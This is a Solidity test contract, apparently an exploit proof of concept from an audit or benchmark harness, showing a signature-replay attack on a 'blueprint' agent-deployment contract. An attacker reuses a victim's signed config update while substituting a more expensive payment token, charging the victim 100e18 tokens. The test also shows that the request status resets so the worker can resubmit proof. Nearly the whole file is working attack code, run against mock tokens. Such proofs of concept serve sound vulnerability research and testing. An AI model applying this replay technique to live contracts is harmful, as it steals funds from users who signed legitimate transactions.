// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_112_L03_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    address private constant FEE = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        MockERC20 tokenB = new MockERC20();
        address alice = vm.addr(ALICE_PK);
        address bob = address(0xB0B);

        // Setup funds before registration so the harness snapshots Alice's starting balance.
        tokenB.mint(alice, 1000e18);
        _measureToken(address(tokenB));
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        _configurePayments(tokenB);
        _approveToken(alice, tokenB);

        bytes32 pid = keccak256(bytes("exploit-project"));
        bytes32 requestID = _createAndPickup(alice, pid);

        string memory cfg = "updated-config";
        bytes memory sig = _signAndFirstUpdate(alice, pid, requestID, cfg);

        // Move request to GeneratedProof.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, requestID, "proof");

        uint256 beforeBal = tokenB.balanceOf(alice);

        // Bob replays the same signature but substitutes the high-cost token.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(tokenB), pid, requestID, cfg, sig);

        uint256 afterBal = tokenB.balanceOf(alice);
        assertEq(beforeBal - afterBal, 100e18, "victim not charged via altered tokenAddress");
        assertEq(tokenB.balanceOf(FEE), 100e18, "fee not collected");

        // Status was reset from GeneratedProof to Pickup, so the worker can resubmit proof.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, requestID, "proof2");
    }

    function _configurePayments(MockERC20 tokenB) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        blueprint.addPaymentAddress(address(tokenB));
        blueprint.setCreateAgentTokenCost(address(tokenB), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(tokenB), 100e18);
    }

    function _approveToken(address alice, MockERC20 tokenB) private {
        vm.prank(alice);
        tokenB.approve(address(blueprint), type(uint256).max);
    }

    function _createAndPickup(address alice, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _signAndFirstUpdate(address alice, bytes32 pid, bytes32 requestID, string memory cfg)
        private
        returns (bytes memory sig)
    {
        address signer;
        (sig, signer) = generateSignature(pid, cfg, "app.crestal.network");
        require(signer == alice, "signer mismatch");

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, cfg, sig
        );
    }
}
